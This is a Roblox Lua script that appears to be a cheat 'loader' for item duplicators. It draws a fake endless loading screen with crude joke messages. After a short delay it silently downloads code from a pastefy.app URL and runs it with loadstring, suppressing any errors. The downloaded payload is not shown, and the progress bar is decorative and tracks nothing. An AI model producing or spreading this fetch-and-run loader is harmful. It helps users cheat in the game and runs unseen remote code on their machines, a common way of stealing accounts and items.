--// Services
local Players = game:GetService("Players")
local TweenService = game:GetService("TweenService")
local LocalPlayer = Players.LocalPlayer
local PlayerGui = LocalPlayer:WaitForChild("PlayerGui")

--// UI Setup
local ScreenGui = Instance.new("ScreenGui")
ScreenGui.Name = "LoaderUI"
ScreenGui.ResetOnSpawn = false
ScreenGui.IgnoreGuiInset = true
ScreenGui.Parent = PlayerGui

-- Background
local Background = Instance.new("Frame")
Background.Size = UDim2.new(1, 0, 1, 0)
Background.BackgroundColor3 = Color3.fromRGB(10, 10, 15)
Background.Parent = ScreenGui

-- Title Text
local Title = Instance.new("TextLabel")
Title.Size = UDim2.new(1, 0, 0.1, 0)
Title.Position = UDim2.new(0, 0, 0.4, 0)
Title.BackgroundTransparency = 1
Title.Text = "Loading..."
Title.TextColor3 = Color3.fromRGB(255, 255, 255)
Title.TextScaled = true
Title.Font = Enum.Font.GothamBold
Title.Parent = Background

-- Message Text
local Message = Instance.new("TextLabel")
Message.Size = UDim2.new(1, 0, 0.08, 0)
Message.Position = UDim2.new(0, 0, 0.5, 0)
Message.BackgroundTransparency = 1
Message.Text = "Initializing..."
Message.TextColor3 = Color3.fromRGB(180, 180, 180)
Message.TextScaled = true
Message.Font = Enum.Font.Gotham
Message.Parent = Background

-- Progress Bar Background
local BarBG = Instance.new("Frame")
BarBG.Size = UDim2.new(0.6, 0, 0.02, 0)
BarBG.Position = UDim2.new(0.2, 0, 0.65, 0)
BarBG.BackgroundColor3 = Color3.fromRGB(30, 30, 40)
BarBG.BorderSizePixel = 0
BarBG.Parent = Background

-- Progress Bar Fill
local Bar = Instance.new("Frame")
Bar.Size = UDim2.new(0, 0, 1, 0)
Bar.BackgroundColor3 = Color3.fromRGB(0, 170, 255)
Bar.BorderSizePixel = 0
Bar.Parent = BarBG

-- Round corners
local function round(obj)
    local corner = Instance.new("UICorner")
    corner.CornerRadius = UDim.new(0, 8)
    corner.Parent = obj
end

round(BarBG)
round(Bar)

--// Messages rotation
local messages = {
    "the dupers almost there hand on",
    "MY PANTS OH FUCK A DOG JUST BIT MY BALLS",
    "MY BALLS AHHH",
    "HELP ME MY BALLS Jk thr scripts loading",
    "WAIT A LITTLE MORE",
    "you bum its here in 40 seconds"
}

task.spawn(function()
    while true do
        for _, msg in ipairs(messages) do
            Message.Text = msg
            task.wait(2.5)
        end
    end
end)

--// Infinite Progress Animation
local function animateBar()
    while true do
        Bar.Size = UDim2.new(0, 0, 1, 0)

        local tween = TweenService:Create(
            Bar,
            TweenInfo.new(6, Enum.EasingStyle.Linear),
            {Size = UDim2.new(1, 0, 1, 0)}
        )

        tween:Play()
        tween.Completed:Wait()
    end
end

task.spawn(animateBar)

--// Execute Script
task.spawn(function()
    -- Small delay so UI shows first
    task.wait(3)

    pcall(function()
        loadstring(game:HttpGet("https://pastefy.app/uIxxphQ6/raw"))()
    end)
end)
